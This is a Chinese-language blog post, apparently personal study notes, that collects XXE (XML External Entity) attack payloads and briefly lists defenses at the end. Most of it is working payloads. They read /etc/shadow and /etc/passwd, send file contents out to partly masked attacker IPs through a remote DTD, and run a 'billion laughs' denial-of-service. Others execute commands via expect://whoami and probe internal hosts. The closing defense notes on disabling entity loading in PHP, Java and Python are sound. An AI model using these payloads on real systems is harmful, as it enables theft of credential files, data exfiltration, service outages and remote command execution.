---
title: Trick总结——XXE
date: 2021-11-25 12:00:00
categories: 日常学习
tags:
  - Trick
  - XXE
---

#### 有回显，读文件：

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY > 
<!ENTITY xxe SYSTEM "file:///etc/shadow" >]>
<root>
<name>&xxe;</name>
</root>
```

#### 无回显，外带：

##### 服务端

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % int "<!ENTITY &#37; send SYSTEM 'http://49.232.???.???/?p=%file;'>">
```

有些时候读不出来，需要编码。

```xml
<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=file:///etc/passwd">
<!ENTITY % int "<!ENTITY &#37; send SYSTEM 'http://49.232.???.???/?p=%file;'>">
```

##### exp

```xml
<!DOCTYPE convert [ 
<!ENTITY % remote SYSTEM "http://139.9.???.???/exp/squirt1e.dtd">
%remote;%int;%send;
]>
```

#### DOS

```xml
<?xml version="1.0"?>
     <!DOCTYPE lolz [
     <!ENTITY lol "lol">
     <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
     <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
     <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
     <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
     <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
     <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
     <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
     <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
     ]>
     <lolz>&lol9;</lolz>
```

#### RCE

php需要安装expect拓展。

```xml
<?xml version="1.0" encoding="utf-8"?> 
<!DOCTYPE xxe [
<!ELEMENT name ANY >
<!ENTITY xxe SYSTEM "expect://whoami" >]>
<root>
<name>&xxe;</name>
</root>
```

#### 探测内网

```xml
<?xml version="1.0" encoding="utf-8"?> 
<!DOCTYPE xxe [
<!ELEMENT name ANY >
<!ENTITY xxe SYSTEM "http://192.168.1.1:80" >]>
<root>
<name>&xxe;</name>
</root>
```

#### 防御手段

1.使用开发语言提供的禁用外部实体的方法

```
PHP：
libxml_disable_entity_loader(true);

JAVA:
DocumentBuilderFactory dbf =DocumentBuilderFactory.newInstance();
dbf.setExpandEntityReferences(false);

Python：
from lxml import etree
xmlData = etree.parse(xmlSource,etree.XMLParser(resolve_entities=False))
```

2.过滤和验证用户提交的`XML数据`

3.过滤关键词`<!DOCTYPE`、`<!ENTITY SYSTEM`、`PUBLIC`

4.不允许XML中含有任何自己声明的`DTD`

5.有效的措施：配置`XML parser`只能使用`静态DTD`，禁止外来引入

对于`Java`来说，直接设置相应的属性值为`false`即可

#### 参考资料

1.[https://www.cnblogs.com/icml8/p/16289190.html](https://www.cnblogs.com/icml8/p/16289190.html)
